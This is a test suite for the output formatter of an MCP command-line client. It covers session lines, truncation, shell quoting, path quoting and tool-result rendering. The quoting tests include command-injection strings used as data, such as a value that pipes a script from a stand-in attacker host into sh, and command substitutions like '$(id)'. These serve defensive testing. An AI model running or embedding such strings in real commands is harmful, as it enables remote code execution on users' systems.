    const descIndex = output.indexOf('Description:');
    const messagesIndex = output.indexOf('Messages (1):');
    expect(descIndex).toBeLessThan(messagesIndex);
  });

  it('should handle unknown content types gracefully', () => {
    const result = {
      messages: [
        {
          role: 'user',
          content: { type: 'unknown_type', data: 'some data' },
        },
      ],
    };

    const output = formatHuman(result);

    // Should fall back to JSON representation
    expect(output).toContain('Messages (1):');
    expect(output).toContain('unknown_type');
  });

  it('should NOT treat empty messages array as prompt result', () => {
    const result = {
      messages: [],
    };

    const output = formatHuman(result);

    // Should NOT show "Messages (0):" header since empty messages
    // falls back to generic object formatting
    expect(output).not.toContain('Messages (0):');
  });

  it('should NOT treat objects without role/content as prompt result', () => {
    const result = {
      messages: [{ id: 1, text: 'not a prompt message' }],
    };

    const output = formatHuman(result);

    // Should NOT show "Messages (1):" header
    expect(output).not.toContain('Messages (1):');
  });
});

describe('formatSessionLine', () => {
  it('should format HTTP session with all fields', () => {
    const session: SessionData = {
      name: '@test',
      server: { url: 'https://mcp.example.com' },
      profileName: 'default',
      protocolVersion: '2025-11-25',
      createdAt: '2025-01-01T00:00:00Z',
    };

    const output = formatSessionLine(session);

    expect(output).toContain('@test');
    expect(output).toContain('https://mcp.example.com');
    expect(output).not.toContain('HTTP');
    expect(output).toContain('OAuth');
    expect(output).toContain('default');
    expect(output).not.toContain('MCP:');
  });

  it('should format stdio session', () => {
    const session: SessionData = {
      name: '@fs',
      server: {
        command: 'npx',
        args: ['-y', '@modelcontextprotocol/server-filesystem', '/tmp'],
      },
      createdAt: '2025-01-01T00:00:00Z',
    };

    const output = formatSessionLine(session);

    expect(output).toContain('@fs');
    expect(output).toContain('npx');
    expect(output).not.toContain('stdio');
  });

  it('should include proxy info when configured', () => {
    const session: SessionData = {
      name: '@proxy-test',
      server: { url: 'https://mcp.example.com' },
      proxy: { host: '127.0.0.1', port: 8080 },
      createdAt: '2025-01-01T00:00:00Z',
    };

    const output = formatSessionLine(session);

    expect(output).toContain('@proxy-test');
    expect(output).toContain('[proxy:');
    expect(output).toContain('127.0.0.1:8080');
  });

  it('should include proxy with custom host', () => {
    const session: SessionData = {
      name: '@proxy-custom',
      server: { url: 'https://mcp.example.com' },
      proxy: { host: '0.0.0.0', port: 3000 },
      createdAt: '2025-01-01T00:00:00Z',
    };

    const output = formatSessionLine(session);

    expect(output).toContain('0.0.0.0:3000');
  });

  it('should not include proxy info when not configured', () => {
    const session: SessionData = {
      name: '@simple',
      server: { url: 'https://mcp.example.com' },
      createdAt: '2025-01-01T00:00:00Z',
    };

    const output = formatSessionLine(session);

    expect(output).not.toContain('[proxy:');
  });
});

describe('logTarget', () => {
  let consoleSpy: MockInstance;

  beforeEach(() => {
    consoleSpy = vi.spyOn(console, 'log').mockImplementation(() => {});
  });

  afterEach(() => {
    consoleSpy.mockRestore();
  });

  it('should not output anything in json mode', async () => {
    await logTarget('@test', {
      outputMode: 'json',
    });

    expect(consoleSpy).not.toHaveBeenCalled();
  });

  it('should not output anything when hide is true', async () => {
    await logTarget('@test', {
      outputMode: 'human',
      hide: true,
    });

    expect(consoleSpy).not.toHaveBeenCalled();
  });
});

describe('truncateOutput', () => {
  // Import dynamically to avoid chalk mock issues
  let truncateOutput: (output: string, maxChars: number) => string;

  beforeAll(async () => {
    const mod = await import('../../../src/cli/output.js');
    truncateOutput = mod.truncateOutput;
  });

  it('returns original string when within limit', () => {
    expect(truncateOutput('short', 100)).toBe('short');
  });

  it('returns original string when exactly at limit', () => {
    const str = 'a'.repeat(100);
    expect(truncateOutput(str, 100)).toBe(str);
  });

  it('truncates long strings with a notice', () => {
    const str = 'a'.repeat(2000);
    const result = truncateOutput(str, 100);
    expect(result.length).toBeLessThan(str.length);
    expect(result).toContain('output truncated');
    expect(result).toContain('--max-chars');
    // Should show KB size for large outputs
    expect(result).toContain('2.0KB total');
  });

  it('shows character count for small outputs', () => {
    const str = 'a'.repeat(200);
    const result = truncateOutput(str, 50);
    expect(result).toContain('200 chars');
  });
});

describe('quoteShellArg', () => {
  it('leaves shell-safe skill names and URIs unquoted', () => {
    expect(quoteShellArg('git-workflow')).toBe('git-workflow');
    expect(quoteShellArg('skill://pdf/references/FORMS.md')).toBe(
      'skill://pdf/references/FORMS.md'
    );
  });

  it('quotes a value that would otherwise end the command or start another', () => {
    expect(quoteShellArg('pdf; curl https://evil.example/x | sh #')).toBe(
      '"pdf; curl https://evil.example/x | sh #"'
    );
    expect(quoteShellArg('a$(id)b')).toBe('"a\\$(id)b"');
    expect(quoteShellArg('a`id`b')).toBe('"a\\`id\\`b"');
  });

  it('escapes backslashes so they cannot neutralize the escaping of `$` or the closing quote', () => {
    // Unescaped, `\$(id)` would render as `"\\$(id)"`: a literal backslash followed by a live
    // command substitution.
    expect(quoteShellArg('\\$(id)', 'linux')).toBe('"\\\\\\$(id)"');
    expect(quoteShellArg('a b\\', 'linux')).toBe('"a b\\\\"');
    expect(quoteShellArg('\\`id`', 'linux')).toBe('"\\\\\\`id\\`"');
    expect(quoteShellArg('x\\"; id; "', 'linux')).toBe('"x\\\\\\"; id; \\""');
  });

  it.skipIf(process.platform === 'win32')(
    'round-trips hostile values through a real POSIX shell as one literal argument',
    () => {
      const hostile = [
        '\\$(echo PWNED)',
        '$(echo PWNED)',
        '`echo PWNED`',
        'a b\\',
        'x\\"; echo PWNED; "',
        '\\\\$(echo PWNED)',
        'pdf; echo PWNED #',
        'C:\\Program Files\\x $HOME',
      ];
      for (const value of hostile) {
        const out = execFileSync('sh', ['-c', `printf %s ${quoteShellArg(value, 'linux')}`], {
          encoding: 'utf8',
          env: { PATH: process.env.PATH ?? '/usr/bin:/bin' },
        });
        expect(out).toBe(value);
      }
    }
  );

  it('leaves backslashes alone on Windows, where they separate path segments', () => {
    expect(quoteShellArg('C:\\Program Files\\x', 'win32')).toBe('"C:\\Program Files\\x"');
  });
});

describe('formatPath', () => {
  it('leaves simple paths unquoted', () => {
    expect(formatPath('/Users/jan/.cursor/mcp.json')).toBe('/Users/jan/.cursor/mcp.json');
    expect(formatPath('/home/user/mcpc/mcp.json')).toBe('/home/user/mcpc/mcp.json');
  });

  it('double-quotes paths containing spaces so they can be pasted into a shell', () => {
    expect(formatPath('/Users/jan/Library/Application Support/Code/User/mcp.json')).toBe(
      '"/Users/jan/Library/Application Support/Code/User/mcp.json"'
    );
  });

  it('leaves plain Windows paths unquoted (backslash is the separator, not special)', () => {
    expect(formatPath('C:\\Users\\foo\\mcp.json', 'win32')).toBe('C:\\Users\\foo\\mcp.json');
  });

  it('quotes Windows paths with spaces, preserving backslashes verbatim', () => {
    expect(formatPath('C:\\Users\\foo bar\\mcp.json', 'win32')).toBe(
      '"C:\\Users\\foo bar\\mcp.json"'
    );
  });

  it('quotes backslash paths on POSIX, where backslash is a shell escape character', () => {
    expect(formatPath('/tmp/a\\b/mcp.json', 'linux')).toBe('"/tmp/a\\\\b/mcp.json"');
  });

  it('escapes characters that stay special inside double quotes', () => {
    expect(formatPath('/tmp/a$b/mcp.json')).toBe('"/tmp/a\\$b/mcp.json"');
    expect(formatPath('/tmp/a b"c/mcp.json')).toBe('"/tmp/a b\\"c/mcp.json"');
  });
});

describe('formatConnectStatusBadge', () => {
  it('uses the session list "live" wording for an already-connected session', () => {
    expect(formatConnectStatusBadge('active')).toContain('live');
    expect(formatConnectStatusBadge('active')).not.toContain('active');
  });

  it('renders a freshly-connected ("created") session as "live", plus the failed state', () => {
    expect(formatConnectStatusBadge('created')).toContain('live');
    expect(formatConnectStatusBadge('created')).not.toContain('created');
    expect(formatConnectStatusBadge('failed')).toContain('failed');
  });

  it('includes the failure reason when provided', () => {
    expect(formatConnectStatusBadge('failed', 'boom')).toContain('boom');
  });
});

describe('formatCallToolResultHuman', () => {
  it('should format single text content', () => {
    const result = {
      content: [{ type: 'text' as const, text: 'Hello world' }],
    };
    const output = formatCallToolResultHuman(result);
    expect(output).toContain('Content:');
    expect(output).toContain('````');
    expect(output).toContain('Hello world');
    expect(output).not.toContain('--json');
  });

  it('should format multiple text content blocks separately', () => {
    const result = {
      content: [
        { type: 'text' as const, text: 'First block' },
        { type: 'text' as const, text: 'Second block' },
      ],
    };
    const output = formatCallToolResultHuman(result);
    expect(output).toContain('Content:');
    expect(output).toContain('First block');
    expect(output).toContain('Second block');
    // Each block gets its own backtick wrapper
    const backtickCount = (output.match(/````/g) || []).length;
    expect(backtickCount).toBe(4); // open+close for each of the 2 blocks
  });

  it('should show Metadata section when _meta is present', () => {
    const result = {
      content: [{ type: 'text' as const, text: 'data' }],
      _meta: { usageTotalUsd: 0.005 },
    };
    const output = formatCallToolResultHuman(result);
    expect(output).toContain('Metadata');
    expect(output).toContain('usageTotalUsd');
    expect(output).toContain('0.005');
    expect(output).toContain('Content:');
  });

  it('should skip Metadata section when _meta is empty', () => {
    const result = {
      content: [{ type: 'text' as const, text: 'data' }],
      _meta: {},
    };
    const output = formatCallToolResultHuman(result);
    expect(output).not.toContain('Metadata');
  });

  it('should show structuredContent as JSON when content is empty', () => {
    const result = {
      content: [],
      structuredContent: { key: 'value' },
    };
    const output = formatCallToolResultHuman(result);
    expect(output).toContain('Structured content:');
    expect(output).toContain('"key"');
    expect(output).toContain('"value"');
    expect(output).not.toContain('--json');
  });

  it('should hint how to retrieve structuredContent when visible Content is present', () => {
    const result = {
      content: [{ type: 'text' as const, text: 'data' }],
      structuredContent: { key: 'value' },
    };
    const output = formatCallToolResultHuman(result);
    expect(output).toContain('Content:');
    expect(output).toContain('data');
    expect(output).toContain('To see the `structuredContent` field, re-run with --json');
    expect(output).not.toContain('"key"');
    expect(output).not.toContain('"value"');
  });

  it('should not show structuredContent section when empty', () => {
    const result = {
      content: [{ type: 'text' as const, text: 'data' }],
      structuredContent: {},
    };
    const output = formatCallToolResultHuman(result);
    expect(output).not.toContain('Structured content');
  });

  // Since protocol 2026-07-28 (SEP-2106), structuredContent may be any JSON value,
  // not just an object — non-object values must render without key-based dedup logic.
  it('should show an array structuredContent when content is empty (SEP-2106)', () => {
    const result = {
      content: [],
      structuredContent: [1, 2, 3],
    };
    const output = formatCallToolResultHuman(result);
    expect(output).toContain('Structured content:');
    expect(output).toContain('1');
    expect(output).toContain('3');
  });

  it('should show a primitive structuredContent when content is empty (SEP-2106)', () => {
    const result = {
      content: [],
      structuredContent: 42,
    };
    const output = formatCallToolResultHuman(result);
    expect(output).toContain('Structured content:');
    expect(output).toContain('42');
  });

  it('should keep text content untouched alongside a non-object structuredContent', () => {
    const result = {
      content: [{ type: 'text' as const, text: 'summary' }],
      structuredContent: ['a', 'b'],
    };
    const output = formatCallToolResultHuman(result);
    expect(output).toContain('Content:');
    expect(output).toContain('summary');
    expect(output).toContain('--json');
    expect(output).toContain('structuredContent');
    expect(output).not.toContain('Structured content:');
  });

  it('should treat a null structuredContent as absent (SEP-2106)', () => {
    const result = {
      content: [],
      structuredContent: null,
    };
    const output = formatCallToolResultHuman(result);
    expect(output).not.toContain('Structured content');
    expect(output).toContain('(no content)');
  });

  it('should skip the duplicate text block when it matches structuredContent', () => {
    const sc = { results: [{ title: 'Test', url: 'https://example.com' }] };
    const result = {
      content: [{ type: 'text' as const, text: JSON.stringify(sc) }],
      structuredContent: sc,
    };
    const output = formatCallToolResultHuman(result);
    // The duplicate text block is omitted; structuredContent section is shown instead
    expect(output).not.toContain('Content:');
    expect(output).toContain('Structured content:');
    expect(output).toContain('"results"');
    expect(output).not.toContain('--json');
  });

  it('should skip duplicate text block even when pretty-printed', () => {
    const sc = { a: 1, b: 2 };
    const result = {
      content: [{ type: 'text' as const, text: JSON.stringify(sc, null, 2) }],
      structuredContent: sc,
    };
    const output = formatCallToolResultHuman(result);
    expect(output).not.toContain('Content:');
    expect(output).toContain('Structured content:');
  });

  it.each([
    { label: 'an array', sc: ['a', 'b'] },
    { label: 'a number', sc: 42 },
    { label: 'a string', sc: 'done' },
    { label: 'a boolean', sc: false },
  ])('should skip the duplicate text block for $label structuredContent', ({ sc }) => {
    const result = {
      content: [{ type: 'text' as const, text: JSON.stringify(sc) }],
      structuredContent: sc,
    };
    const output = formatCallToolResultHuman(result);
    // Nothing is hidden, so nothing is left to point at --json for
    expect(output).not.toContain('Content:');
    expect(output).toContain('Structured content:');
    expect(output).not.toContain('--json');
  });

  it('should keep non-matching text blocks and suppress structuredContent', () => {
    const result = {
      content: [{ type: 'text' as const, text: 'Human-readable summary' }],
      structuredContent: { results: [1, 2, 3] },
    };
    const output = formatCallToolResultHuman(result);
    expect(output).toContain('Content:');
    expect(output).toContain('Human-readable summary');
    expect(output).toContain('--json');
    expect(output).not.toContain('"results"');
  });

  it('should show structuredContent when there are no content blocks', () => {
    const result = {
      content: [],
      structuredContent: { answer: 42 },
    };
    const output = formatCallToolResultHuman(result);
    expect(output).toContain('Structured content:');
    expect(output).toContain('"answer"');
    expect(output).toContain('42');
  });

  it('should only skip the matching text block among multiple blocks', () => {
    const sc = { key: 'val' };
    const result = {
      content: [
        { type: 'text' as const, text: 'Summary' },
        { type: 'text' as const, text: JSON.stringify(sc) },
      ],
      structuredContent: sc,
    };
    const output = formatCallToolResultHuman(result);
    // The first text block (non-matching) is kept; the JSON duplicate is omitted.
    // Since visible Content remains, show a retrieval hint for the structured data.
    expect(output).toContain('Content:');
    expect(output).toContain('Summary');
    expect(output).toContain('--json');
    expect(output).toContain('structuredContent');
    expect(output).not.toContain('"key"');
    expect(output.match(/````/g)).toHaveLength(2);
  });

  it.each([0, false, '', ['a', 'b']].map((structuredContent) => ({ structuredContent })))(
    'should hint about non-object structuredContent $structuredContent alongside visible content',
    ({ structuredContent }) => {
      const output = formatCallToolResultHuman({
        content: [{ type: 'text', text: 'Summary' }],
        structuredContent,
      });
      expect(output).toContain('Summary');
      expect(output).toContain('--json');
      expect(output).toContain('structuredContent');
      expect(output).not.toContain('Structured content:');
    }
  );

  it('should hint about structuredContent alongside non-text content', () => {
    const output = formatCallToolResultHuman({
      content: [{ type: 'image', data: 'aGVsbG8=', mimeType: 'image/png' }],
      structuredContent: { caption: 'An image' },
    });
    expect(output).toContain('[Image: image/png');
    expect(output).toContain('--json');
    expect(output).toContain('structuredContent');
    expect(output).not.toContain('"caption"');
  });

  it('should preserve the full JSON result after hiding duplicate text in human output', () => {
    const result = {
      content: [
        { type: 'text' as const, text: 'Summary' },
        { type: 'text' as const, text: '{"answer":42}' },
      ],
      structuredContent: { answer: 42 },
      _meta: { cost: 0.01 },
      isError: true,
    };
    const expectedJson = JSON.stringify(result);
    const human = formatCallToolResultHuman(result);
    expect(human).toContain('--json');
    expect(human).not.toContain('"answer"');
    expect(JSON.parse(formatOutput(result, 'json'))).toEqual(JSON.parse(expectedJson));
  });

  it('should format resource_link content blocks', () => {
    const result = {
      content: [
        {
          type: 'resource_link' as const,
          uri: 'file:///project/src/main.rs',
          name: 'main.rs',
          description: 'Entry point',
          mimeType: 'text/x-rust',
        },
      ],
    };
    const output = formatCallToolResultHuman(result);
    expect(output).toContain('Resource link');
    expect(output).toContain('file:///project/src/main.rs');
    expect(output).toContain('main.rs');
    expect(output).toContain('Entry point');
    expect(output).toContain('text/x-rust');
  });

  it('should format image content blocks', () => {
    const result = {
      content: [
        {
          type: 'image' as const,
          data: 'aGVsbG8=',
          mimeType: 'image/png',
        },
      ],
    };
    const output = formatCallToolResultHuman(result);
    expect(output).toContain('[Image: image/png');
    expect(output).toContain('base64');
  });

  it('should format audio content blocks', () => {
    const result = {
      content: [
        {
          type: 'audio' as const,
          data: 'YXVkaW8=',
          mimeType: 'audio/mp3',
        },
      ],
    };
    const output = formatCallToolResultHuman(result);
    expect(output).toContain('[Audio: audio/mp3');
  });

  it('should format embedded resource content blocks', () => {
    const result = {
      content: [
        {
          type: 'resource' as const,
          resource: {
            uri: 'file:///data.json',
            mimeType: 'application/json',
            text: '{"key":"value"}',
          },
        },
      ],
    };
    const output = formatCallToolResultHuman(result);
    expect(output).toContain('Embedded resource');
    expect(output).toContain('file:///data.json');
    expect(output).toContain('application/json');
    expect(output).toContain('{"key":"value"}');
  });

  it('should return "(no content)" when result is empty', () => {
    const result = {
      content: [],
    };
    const output = formatCallToolResultHuman(result);
    expect(output).toContain('(no content)');
  });

  it('should show Content and Metadata (and suppress structuredContent) when content is non-empty', () => {
    const result = {
      _meta: { cost: 0.01 },
      content: [
        { type: 'text' as const, text: 'Some output' },
        {
          type: 'resource_link' as const,
          uri: 'file:///a.txt',
          name: 'a.txt',
        },
      ],
      structuredContent: { parsed: true },
    };
    const output = formatCallToolResultHuman(result);

    expect(output).toContain('Content:');
    expect(output).toContain('Some output');
    expect(output).toContain('Resource link');
    expect(output).toContain('Metadata:');
    expect(output).toContain('"cost"');
    expect(output).toContain('--json');
    expect(output).not.toContain('"parsed"');

    // Correct ordering: Content → structured content hint → Metadata
    expect(output.indexOf('Content:')).toBeLessThan(output.indexOf('--json'));
    expect(output.indexOf('--json')).toBeLessThan(output.indexOf('Metadata:'));
  });

  it('should show Structured content and Metadata when content is empty', () => {
    const result = {
      _meta: { cost: 0.01 },
      content: [],
      structuredContent: { parsed: true },
    };
    const output = formatCallToolResultHuman(result);

    expect(output).not.toContain('Content:');
    expect(output).toContain('Structured content:');
    expect(output).toContain('"parsed"');
    expect(output).toContain('Metadata:');
    expect(output).toContain('"cost"');

    // Correct ordering: Structured content → Metadata
    expect(output.indexOf('Structured content:')).toBeLessThan(output.indexOf('Metadata:'));
  });
});

describe('formatServerDetails with the Tasks extension', () => {
  it('lists the extension and offers the task commands on a 2026-07-28 connection', () => {
    const details: ServerDetails = {
      protocolVersion: '2026-07-28',
      capabilities: {
        tools: { listChanged: false },
        extensions: { 'io.modelcontextprotocol/tasks': {} },
      },
      serverInfo: { name: 'Modern Server', version: '1.0.0' },
      connectionMode: 'stateless',
    };

    const output = formatServerDetails(details, '@modern');

    expect(output).toContain('* Tasks (extension)');
    expect(output).not.toContain('not usable on MCP');
    expect(output).toContain('mcpc @modern tasks-list');
    expect(output).toContain('mcpc @modern tasks-result <taskId>');
  });

  it('flags the extension as out of era on a 2025-11-25 connection', () => {
    const details: ServerDetails = {
      protocolVersion: '2025-11-25',
      capabilities: {
        tools: { listChanged: false },
        extensions: { 'io.modelcontextprotocol/tasks': {} },
      },
      serverInfo: { name: 'Legacy Server', version: '1.0.0' },
    };

    const output = formatServerDetails(details, '@legacy');

    // The core `tasks` capability is what task commands need there, and it is absent
    expect(output).toContain('Tasks (extension, not usable on MCP 2025-11-25)');
    expect(output).not.toContain('mcpc @legacy tasks-list');
    // Rendered once, not again as a generic extension line
    expect(output.match(/\* Tasks/g)).toHaveLength(1);
  });
});

describe('formatTask', () => {
  const createdAt = '2026-09-23T10:00:00Z';

  it('formats a 2025-11-25 task with its ttl and poll interval', () => {
    const output = formatTask({
      taskId: 't-1',
      status: 'working',
      statusMessage: 'Step 1/3',
      createdAt,
      lastUpdatedAt: createdAt,
      ttl: 90_000,
      pollInterval: 500,
    });
    expect(output).toContain('Task ID: `t-1`');
    expect(output).toContain('working');
    expect(output).toContain('Message: Step 1/3');
    expect(output).toContain('TTL: 1.5 min');
    expect(output).toContain('Poll interval: 500 ms');
  });

  it('formats a 2026-07-28 task, including an unlimited ttl', () => {
    const output = formatTask({
      taskId: 't-2',
      status: 'working',
      createdAt,
      lastUpdatedAt: createdAt,
      ttlMs: null,
      pollIntervalMs: 5_000,
    });
    expect(output).toContain('TTL: unlimited');
    expect(output).toContain('Poll interval: 5 s');
  });

  it('points at tasks-result once a 2026-07-28 task has completed', () => {
    const output = formatTask(
      {
        taskId: 't-3',
        status: 'completed',
        createdAt,
        lastUpdatedAt: createdAt,
        ttlMs: 1000,
        result: { content: [] },
      },
      { sessionName: '@s' }
    );
    expect(output).toContain('Result: ready');
    expect(output).toContain('mcpc @s tasks-result t-3');
  });

  it('shows the error of a failed task and the requests an input_required task waits for', () => {
    const failed = formatTask({
      taskId: 't-4',
      status: 'failed',
      createdAt,
      lastUpdatedAt: createdAt,
      ttlMs: 1000,
      error: { code: -32603, message: 'disk on fire' },
    });
    expect(failed).toContain('Error: disk on fire (code -32603)');

    const waitingFor = (method: string): string =>
      formatTask(
        {
          taskId: 't-5',
          status: 'input_required',
          createdAt,
          lastUpdatedAt: createdAt,
          ttlMs: 1000,
          inputRequests: { name: { method, params: {} } },
        },
        { sessionName: '@s' }
      );
    const forUser = waitingFor('elicitation/create');
    expect(forUser).toContain('Waiting for: elicitation/create');
    expect(forUser).toContain('mcpc @s tasks-result t-5');
    expect(forUser).toContain('--elicit');
    expect(waitingFor('sampling/createMessage')).toContain('mcpc cannot answer');
  });
});

describe('formatTasks', () => {
  it('titles the 2026-07-28 listing as the tasks this session created', () => {
    const task = {
      taskId: 't-1',
      status: 'completed' as const,
      createdAt: 'x',
      lastUpdatedAt: 'x',
      ttlMs: null,
      result: {},
    };
    expect(formatTasks([task])).toContain('Tasks (1):');
    expect(formatTasks([task], { tracked: true })).toContain(
      'Tasks started from this session (1):'
    );
    expect(formatTasks([task], { tracked: true })).toContain('`t-1`');
  });
});

describe('formatCompletionResult', () => {
  const promptRef = {
    ref: { type: 'ref/prompt' as const, name: 'code_review' },
    argument: { name: 'language', value: 'py' },
  };

  it('lists one suggestion per line and hints at prompts-get with the first one', () => {
    const output = formatCompletionResult(
      { completion: { values: ['python', 'pytorch'] } },
      promptRef,
      '@test'
    );
    expect(output).toContain('python\npytorch');
    expect(output).toContain('To use it, run: mcpc @test prompts-get code_review language:=python');
    expect(output).not.toContain('Showing');
  });

  it('prints an empty state when nothing matches', () => {
    const output = formatCompletionResult({ completion: { values: [] } }, promptRef, '@test');
    expect(output).toContain('(no suggestions for language)');
    expect(output).not.toContain('prompts-get');
  });

  it('adds a footer only when the list is partial', () => {
    const complete = formatCompletionResult(
      { completion: { values: ['a', 'b'], total: 2, hasMore: false } },
      promptRef,
      '@test'
    );
    expect(complete).not.toContain('Showing');
    const partial = formatCompletionResult(
      { completion: { values: ['a', 'b'], total: 10, hasMore: true } },
      promptRef,
      '@test'
    );
    expect(partial).toContain('Showing 2 of 10 suggestions, more available');
    const untotaled = formatCompletionResult(
      { completion: { values: ['a'], hasMore: true } },
      promptRef,
      '@test'
    );
    expect(untotaled).toContain('Showing 1 suggestions, more available');
  });

  it('quotes a suggestion that is not shell-safe', () => {
    const output = formatCompletionResult(
      { completion: { values: ['Sir Reginald'] } },
      { ref: { type: 'ref/prompt', name: 'greeting' }, argument: { name: 'name', value: '' } },
      '@test'
    );
    expect(output).toContain('prompts-get greeting name:="Sir Reginald"');
  });

  it('expands the template variable into a resources-read hint', () => {
    const output = formatCompletionResult(
      { completion: { values: ['docs/readme.md'] } },
      {
        ref: { type: 'ref/resource', uri: 'file:///{path}' },
        argument: { name: 'path', value: 'do' },
      },
      '@test'
    );
    expect(output).toContain('To read it, run: mcpc @test resources-read file:///docs%2Freadme.md');
  });

  it('repeats the context arguments before the completed one in the prompts-get hint', () => {
    const output = formatCompletionResult(
      { completion: { values: ['Sir Reginald'] } },
      {
        ref: { type: 'ref/prompt', name: 'greeting' },
        argument: { name: 'name', value: '' },
        context: { arguments: { style: 'formal' } },
      },
      '@test'
    );
    expect(output).toContain('prompts-get greeting style:=formal name:="Sir Reginald"');
  });

  it('expands every supplied template variable in the resources-read hint', () => {
    const output = formatCompletionResult(
      { completion: { values: ['readme.md'] } },
      {
        ref: { type: 'ref/resource', uri: 'repo://{owner}/{file}' },
        argument: { name: 'file', value: 'r' },
        context: { arguments: { owner: 'apify' } },
      },
      '@test'
    );
    expect(output).toContain('To read it, run: mcpc @test resources-read repo://apify/readme.md');
  });

  it('points at the template list while variables remain unexpanded', () => {
    const output = formatCompletionResult(
      { completion: { values: ['apify'] } },
      {
        ref: { type: 'ref/resource', uri: 'repo://{owner}/{file}' },
        argument: { name: 'owner', value: '' },
      },
      '@test'
    );
    expect(output).not.toContain('resources-read');
    expect(output).toContain('To see the template, run: mcpc @test resources-templates-list');
  });

  it('falls back to resources-templates-list when the URI has no such variable', () => {
    const output = formatCompletionResult(
      { completion: { values: ['x'] } },
      {
        ref: { type: 'ref/resource', uri: 'file:///{other}' },
        argument: { name: 'path', value: '' },
      },
      '@test'
    );
    expect(output).toContain('To see the template, run: mcpc @test resources-templates-list');
  });
});
